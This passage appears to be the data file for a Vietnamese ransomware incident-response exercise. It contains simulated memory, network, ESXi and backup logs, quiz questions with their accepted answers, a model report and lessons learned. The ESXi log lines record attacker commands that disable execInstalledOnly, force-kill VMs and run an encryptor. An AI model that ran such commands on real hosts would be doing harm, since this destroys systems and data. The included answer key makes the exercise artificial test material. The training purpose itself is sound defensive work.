inj# malfind | 6120 | 4980 | svchost.exe | 0x1f0000 PAGE_EXECUTE_READWRITE, đầu vùng nhớ 4d 5a (MZ)
malfind | 3316 | 712 | MsMpEng.exe | 0x26b0000 PAGE_EXECUTE_READWRITE, không có MZ`),
    },
    {
      id: 'net', name: 'Kết nối mạng (Zeek conn)', from: 'TAP ở lõi', tool: 'zeek-cut, đổi giờ sang dạng đọc được', tz: 0,
      cols: ['Giờ (UTC)', 'Nguồn', 'Đích', 'Cổng', 'Giao thức', 'Trạng thái', 'Byte gửi đi', 'Byte nhận về'],
      note: 'Bảng đã lược các kết nối bình thường lặp lại.',
      rows: table('net', `
2026-12-05 17:44:30 | 10.30.200.44 | 10.30.1.15 | 3389 | tcp | SF | 8120331 | 90211804
${beacon('10.30.1.15', '203.0.113.201', 18 * 60, 5, 1, '2026-12-05')}
2026-12-05 18:08:11 | 10.30.1.15 | 10.30.1.21 | 445 | tcp | S0 | 0 | 0
2026-12-05 18:08:11 | 10.30.1.15 | 10.30.1.22 | 445 | tcp | S0 | 0 | 0
2026-12-05 18:08:12 | 10.30.1.15 | 10.30.1.30 | 445 | tcp | SF | 1420 | 1980
2026-12-05 18:20:33 | 10.30.1.15 | 10.30.1.10 | 445 | tcp | SF | 30220 | 41870
2026-12-05 18:21:05 | 10.30.1.15 | 10.30.1.10 | 49667 | tcp | SF | 210334 | 18220410
exf# 2026-12-05 19:04:10 | 10.30.1.30 | 203.0.113.210 | 443 | tcp | SF | 41446711296 | 90233120
2026-12-05 20:10:00 | 10.30.1.40 | 192.0.2.10 | 443 | tcp | SF | 50210 | 99120
2026-12-05 20:55:09 | 10.30.1.15 | 10.30.1.40 | 3389 | tcp | SF | 902110 | 12033400
esx# 2026-12-05 21:36:50 | 10.30.1.15 | 10.30.2.13 | 22 | tcp | SF | 2240110 | 88120`),
    },
    {
      id: 'esx', name: 'Nhật ký ESXi', from: 'esx03', tool: 'gói vm-support: auth.log, shell.log, hostd.log', tz: 0,
      cols: ['Giờ (UTC)', 'Tệp', 'Nội dung'],
      note: 'ESXi mặc định ghi UTC và có thể chỉ giữ nhật ký trong bộ nhớ tạm. Khởi động lại máy trước khi lấy gói là mất.',
      rows: table('esx', `
2026-12-05 09:10:11 | hostd.log | User vpxuser@10.30.1.50 logged in
2026-12-05 21:36:20 | hostd.log | SSH service started, user root@10.30.1.15
ssh# 2026-12-05 21:36:52 | auth.log | Accepted keyboard-interactive/pam for root from 10.30.1.15 port 52210
2026-12-05 21:38:04 | shell.log | [root]: esxcli vm process list
vib# 2026-12-05 21:39:15 | shell.log | [root]: esxcli system settings advanced set -o /User/execInstalledOnly -i 0
2026-12-05 21:40:31 | shell.log | [root]: chmod +x /tmp/e
2026-12-05 21:41:02 | shell.log | [root]: esxcli vm process kill --type=force (lặp cho 31 máy)
enc# 2026-12-05 21:43:18 | shell.log | [root]: /tmp/e /vmfs/volumes/ds-03
2026-12-05 21:47:00 | hostd.log | VM srv-app-11: trạng thái tắt, không mở được ổ đĩa`),
    },
    {
      id: 'bkp', name: 'Lịch sử sao lưu', from: 'bkp01 và kho bất biến', tool: 'xuất từ phần mềm sao lưu', tz: 0,
      cols: ['Giờ xong (UTC)', 'Bản', 'Nơi lưu', 'Trạng thái', 'Ghi chú'],
      note: 'Kho bất biến (immutable) không cho xóa trong 30 ngày, kể cả quản trị viên.',
      rows: table('bkp', `
2026-11-28 23:40:00 | Toàn phần tuần 48 | Kho bất biến | Nguyên vẹn | thử khôi phục đạt 29/11
good# 2026-11-30 23:35:00 | Gia tăng | Kho bất biến | Nguyên vẹn | chưa thử khôi phục
2026-12-02 23:36:00 | Gia tăng | Kho bất biến | Nguyên vẹn | chưa thử khôi phục
2026-12-04 23:36:00 | Gia tăng | Kho bất biến | Nguyên vẹn | chưa thử khôi phục
del# 2026-12-05 21:05:30 | Tất cả bản tại chỗ | Ổ trên bkp01 | ĐÃ XÓA | bởi adm_sync, từ bảng điều khiển`),
    },
  ],
  stages: [
    {
      title: 'Lần ngược từ hiện trường', asks: [
        { id: 'src', kind: 'text', title: 'Kẻ tấn công vào esx03 từ máy nào?', placeholder: 'tên máy hoặc IP', accept: ['jump01', '10.30.1.15'], proof: ['esx:ssh', 'net:esx'], hint: 'auth.log của ESXi.', explain: 'root đăng nhập SSH từ 10.30.1.15. Kết nối Zeek cùng lúc xác nhận. Bắt đầu từ hiện trường rồi đi ngược từng chặng là cách chắc nhất.' },
        { id: 'pid', kind: 'text', title: 'PID của tiến trình độc trong bộ nhớ jump01?', placeholder: 'số', accept: ['6120', 'pid 6120'], proof: ['mem:bad', 'mem:c2', 'mem:inj'], hint: 'svchost.exe nào có cha không phải services.exe?', explain: 'PID 6120: sai đường dẫn, sai cha, không có -k, có vùng nhớ vừa ghi vừa chạy bắt đầu bằng MZ, và đang nối ra 203.0.113.201. MsMpEng cũng bị malfind nêu tên nhưng là báo nhầm quen thuộc của phần mềm diệt virus.' },
        { id: 'logon', kind: 'pick', title: 'Trên dc01, hai dòng 4662 cùng quyền Get-Changes-All. Dòng nào là tấn công và vì sao?', proof: ['win:dcs', 'win:net'], hint: 'Ai được phép nhân bản thư mục? Dùng LogonId để tìm máy nguồn.', explain: 'Domain controller nhân bản với nhau là bình thường (DC02$). Tài khoản sao lưu xin nhân bản từ máy nhảy là DCSync: nó lấy được hash của mọi tài khoản, gồm cả krbtgt. LogonId 0x5A1C2F nối tới 4624 từ 10.30.1.15.', options: [
          { text: 'DC02$, vì tài khoản có dấu $ là lạ', ok: false, why: 'Dấu $ là tài khoản máy. Một DC nhân bản là việc hằng ngày.' },
          { text: 'svc_backup, vì không phải DC mà xin nhân bản, và phiên đến từ jump01', ok: true, why: 'Đó là DCSync.' },
          { text: 'Cả hai đều bình thường', ok: false, why: 'Tài khoản dịch vụ sao lưu không cần quyền này từ máy nhảy.' },
        ] },
        { id: 'cred', kind: 'text', title: 'ID sự kiện Sysmon nào cho thấy mật khẩu bị lấy từ bộ nhớ trên jump01?', placeholder: 'số', accept: ['10', 'sysmon 10', 'event 10', 'id 10'], proof: ['win:lsa'], hint: 'Ai mở lsass.exe với quyền đọc bộ nhớ (0x10)?', explain: 'Sysmon 10 là ProcessAccess. Quyền 0x1010 gồm đọc bộ nhớ (0x0010). Phần mềm diệt virus cũng mở lsass nhưng với 0x1000, chỉ hỏi thông tin. Nhờ vậy svc_backup lộ ra 9 phút sau.' },
      ],
    },
    {
      title: 'Đường vào và thời gian nằm vùng', asks: [
        { id: 'acct', kind: 'text', title: 'Tài khoản nào là đường vào ban đầu?', placeholder: 'tên tài khoản', accept: ['vendor.hvac'], proof: ['vpn:first', 'vpn:sec'], hint: 'IP lạ nào đăng nhập VPN thành công?', explain: 'Tài khoản nhà thầu điều hòa, được miễn MFA. Trước đó cùng IP thử nhiều tài khoản mỗi tài khoản một lần: password spraying, né khóa tài khoản.' },
        { id: 'start', kind: 'text', title: 'Lần đầu kẻ tấn công vào được là lúc nào? (YYYY-MM-DD HH:MM UTC)', placeholder: '2026-..-.. ..:..', accept: ['2026-12-01 03:12', '2026-12-01 03:12:07'], proof: ['vpn:first', 'win:rc'], hint: 'Không phải ngày 5/12. Lọc toàn bộ nhật ký VPN theo IP của kẻ tấn công.', explain: 'Ngày 1/12 chúng vào 4 phút, lên được jump01, rồi bỏ đi. Bốn ngày rưỡi sau mới quay lại. Lấy mốc 5/12 là lỗi kinh điển: bạn sẽ chọn nhầm bản sao lưu và bỏ sót việc đã xảy ra trong khoảng đó.' },
        { id: 'restore', kind: 'text', title: 'Bản sao lưu gần nhất hoàn thành TRƯỚC khi kẻ tấn công vào lần đầu? (ngày, YYYY-MM-DD)', placeholder: '2026-..-..', accept: ['2026-11-30', '30/11', '30/11/2026'], proof: ['bkp:good', 'vpn:first'], hint: 'Lần vào đầu là 03:12 ngày 1/12.', explain: 'Bản 30/11 xong lúc 23:35, trước lần vào đầu khoảng ba tiếng rưỡi. Các bản 2/12 và 4/12 còn nguyên và vẫn có ích để lấy dữ liệu mới hơn, nhưng phải quét trong vùng cách ly, không khôi phục cả hệ điều hành từ đó.' },
      ],
    },
    {
      title: 'Thiệt hại', asks: [
        { id: 'exfil', kind: 'text', title: 'Khoảng bao nhiêu GB rời file01? (làm tròn một chữ số, 1 GB = 1.073.741.824 byte)', placeholder: 'số GB', accept: ['38.6', '38,6', '38.6 gb', '38,6 gb', '38.6gb', '38,6gb'], proof: ['net:exf', 'win:rcl'], hint: '41.446.711.296 chia 1.073.741.824.', explain: '38,6 GB tới 203.0.113.210 bắt đầu 19:04, ngay sau khi rc.exe (rclone đổi tên) chạy. Vậy đây là tống tiền kép: mã hóa và dọa công bố. Khôi phục xong từ bản lưu vẫn chưa hết chuyện.' },
        { id: 'assess', kind: 'multi', title: 'Những nhận định nào có bằng chứng đỡ?', proof: ['win:dcs', 'win:da', 'bkp:del', 'win:clr'], hint: 'Tách điều thấy với điều đoán.', explain: 'Việc thiếu dấu vết trên jump01 sau 21:31 không có nghĩa là không có gì: nhật ký đã bị xóa. Ghi khoảng trống vào báo cáo.', options: [
          { text: 'Toàn bộ hash của miền phải coi là đã lộ', ok: true, why: 'DCSync thành công với quyền Get-Changes-All.' },
          { text: 'Còn một tài khoản Domain Admins do kẻ tấn công tạo', ok: true, why: 'adm_sync, 4720 và 4728.' },
          { text: 'Các máy esx khác chắc chắn sạch', ok: false, why: 'Chưa thấy khác với chắc chắn. Mật khẩu root có dùng chung không?' },
          { text: 'Bản sao lưu tại chỗ không dùng được, kho bất biến còn nguyên', ok: true, why: 'Bảng sao lưu ghi rõ.' },
        ] },
      ],
    },
    {
      title: 'Ngăn chặn và đuổi ra', asks: [
        { id: 'now', kind: 'multi', title: '04:55, tám phút sau báo động. Chọn các việc làm ngay.', proof: ['mem:c2', 'vpn:sec'], hint: 'Phiên VPN kéo dài 4 giờ 21 phút từ 17:42: lúc này kẻ tấn công còn trong mạng.', explain: 'Theo hướng dẫn StopRansomware của CISA, cô lập trước, phối hợp đồng thời và liên lạc ngoài hệ thống đang bị theo dõi. Tắt máy chỉ khi không cô lập được.', options: [
          { text: 'Ngắt toàn bộ VPN và khóa vendor.hvac', ok: true, why: 'Đường vào đang mở.' },
          { text: 'Cô lập jump01, file01, bkp01, esx03 ở cổng switch, không tắt máy', ok: true, why: 'Giữ bộ nhớ của jump01 và nhật ký tạm của ESXi.' },
          { text: 'Ngắt mạng kho bất biến khỏi vùng quản trị, kiểm tra quyền truy cập nó', ok: true, why: 'Đây là thứ cứu bạn. Bảo vệ trước tiên.' },
          { text: 'Lập kênh liên lạc ngoài: điện thoại, nhóm chat không dùng tài khoản công ty', ok: true, why: 'Kẻ tấn công có Domain Admins, đọc được email.' },
          { text: 'Khôi phục 31 máy ảo ngay lên esx04', ok: false, why: 'Mạng còn kẻ tấn công. Sẽ bị mã hóa lần hai.' },
          { text: 'Khởi động lại esx03 xem máy ảo có lên không', ok: false, why: 'Mất nhật ký tạm, không cứu được gì.' },
        ] },
        { id: 'evict', kind: 'multi', title: 'Để đuổi hẳn khỏi miền, những việc nào bắt buộc?', proof: ['win:dcs', 'win:new'], hint: 'Chúng có hash của krbtgt.', explain: 'Có hash krbtgt là tự ký được vé Kerberos (golden ticket) cho bất kỳ ai. Microsoft hướng dẫn đổi hai lần vì tài khoản nhớ hai mật khẩu gần nhất, cách nhau ít nhất 10 giờ theo thời hạn vé mặc định. Trong sự cố đang diễn ra, có đội đổi lần hai ngay sau khi nhân bản xong và chấp nhận gián đoạn: đó là quyết định của chỉ huy.', options: [
          { text: 'Đổi mật khẩu krbtgt hai lần, đợi nhân bản và hết hạn vé giữa hai lần', ok: true, why: 'Một lần chưa đủ.' },
          { text: 'Đổi mật khẩu mọi tài khoản đặc quyền và dịch vụ, gồm svc_backup, root của ESXi', ok: true, why: 'Hash đã lộ.' },
          { text: 'Xóa adm_sync và rà mọi thay đổi AD từ 1/12: nhóm, GPO, ủy quyền, lịch tác vụ', ok: true, why: 'Tìm cửa quay lại khác.' },
          { text: 'Bỏ quyền nhân bản của svc_backup', ok: true, why: 'Quyền thừa đã cho phép DCSync.' },
          { text: 'Chỉ đổi mật khẩu vendor.hvac và quét virus', ok: false, why: 'Chúng không cần tài khoản đó nữa.' },
        ] },
        { id: 'deadline', kind: 'text', title: 'Phát hiện lúc 04:47 ngày 6/12. Hạn gửi thông báo ban đầu 24 giờ là khi nào? (HH:MM DD/MM, giờ VN)', placeholder: 'HH:MM DD/MM', accept: ['04:47 07/12', '4:47 7/12', '04:47 7/12', '4:47 07/12'], proof: [], hint: 'Tính từ lúc phát hiện, không từ lúc hiểu rõ.', explain: 'Nghị định 331/2026 đặt mốc 24 giờ cho thông báo ban đầu với sự cố nghiêm trọng, 72 giờ cho báo cáo nguyên nhân và khắc phục. Pháp chế xác nhận mức độ và nơi nhận. Gián đoạn nghiêm trọng có thể phải báo ngay.' },
      ],
    },
  ],
  reportChecks: ['Câu đầu nói được: bị gì, còn chạy gì, khôi phục được không', 'Mốc vào đầu tiên là 1/12, không phải 5/12', 'Nói rõ có dữ liệu bị lấy, 38,6 GB, và chưa biết gồm những tệp nào', 'Nêu khoảng trống: nhật ký jump01 bị xóa lúc 21:31 UTC', 'Nêu điểm khôi phục và rủi ro của các bản sau đó', 'Các quyết định cần lãnh đạo: thứ tự khôi phục, đổi krbtgt, thông báo, lập trường về tiền chuộc'],
  report: 'KẾT LUẬN. Ransomware đã mã hóa 31 máy ảo trên esx03 lúc 21:43 UTC ngày 5/12. Kẻ tấn công có quyền cao nhất trong miền và đã lấy khoảng 38,6 GB từ máy chủ tệp. Bản sao lưu bất biến còn nguyên: khôi phục được. Độ tin cậy: cao.\n\nĐƯỜNG VÀO. Tài khoản nhà thầu vendor.hvac, không MFA, bị dò mật khẩu từ 198.51.100.140. Vào lần đầu 03:12 UTC ngày 1/12, quay lại 17:42 UTC ngày 5/12.\n\nDIỄN BIẾN 5/12 (UTC). 17:44 lên jump01. 18:11 lấy mật khẩu từ bộ nhớ. 18:21 DCSync bằng svc_backup. 18:36 tạo adm_sync, thêm vào Domain Admins. 19:04 chuyển dữ liệu từ file01 ra 203.0.113.210. 21:05 xóa bản sao lưu tại chỗ. 21:36 vào esx03. 21:43 mã hóa.\n\nCHƯA BIẾT. Việc đã làm trên jump01 sau 21:31 (nhật ký bị xóa). Danh sách tệp cụ thể trong 38,6 GB. Các máy esx khác đang kiểm tra.\n\nKHÔI PHỤC. Dựng vùng sạch và dựng lại miền trước. Hệ điều hành lấy từ bản 30/11, dữ liệu mới hơn lấy từ bản 2/12 và 4/12 sau khi quét.\n\nCẦN QUYẾT. (1) Thứ tự dịch vụ khôi phục. (2) Thời điểm đổi krbtgt hai lần, chấp nhận gián đoạn đăng nhập. (3) Gửi thông báo ban đầu trước 04:47 ngày 7/12. (4) Cách trả lời khách về dữ liệu bị lấy. Đội kỹ thuật không liên hệ kẻ tấn công.',
  attack: [
    ['Credential Access', 'T1110.003 Password Spraying', 'VPN 1/12 02:40'],
    ['Initial Access', 'T1078 Valid Accounts, T1133 External Remote Services', 'vendor.hvac'],
    ['Credential Access', 'T1003.001 LSASS Memory', 'Sysmon 10'],
    ['Credential Access', 'T1003.006 DCSync', '4662 trên dc01'],
    ['Persistence', 'T1136.002 Domain Account', 'adm_sync'],
    ['Exfiltration', 'T1567 Exfiltration Over Web Service', 'rc.exe, 38,6 GB'],
    ['Impact', 'T1490 Inhibit System Recovery', 'vssadmin, xóa bản lưu'],
    ['Impact', 'T1486 Data Encrypted for Impact', '/tmp/e trên esx03'],
  ],
  lessons: ['Mọi tài khoản vào từ xa phải có MFA, kể cả nhà thầu. Ngoại lệ phải có hạn.', 'Năm cơ hội phát hiện trước khi mã hóa: spraying, RDP từ dải VPN nhà thầu, Sysmon 10 vào lsass, DCSync, 38,6 GB đi ra. Viết luật cho cả năm.', 'ESXi: tắt SSH khi không dùng, đặt mạng quản lý riêng, đẩy nhật ký ra ngoài, giữ execInstalledOnly bật.', 'Kho bất biến đã cứu công ty. Thử khôi phục định kỳ, không đợi sự cố.'],
  links: [['Playbook ransomware và đuổi khỏi AD', '/hoc/m11-pb-ransom'], ['Phân tích bộ nhớ', '/hoc/m11-memory'], ['Bằng chứng trên Windows', '/hoc/m11-windows']],
};
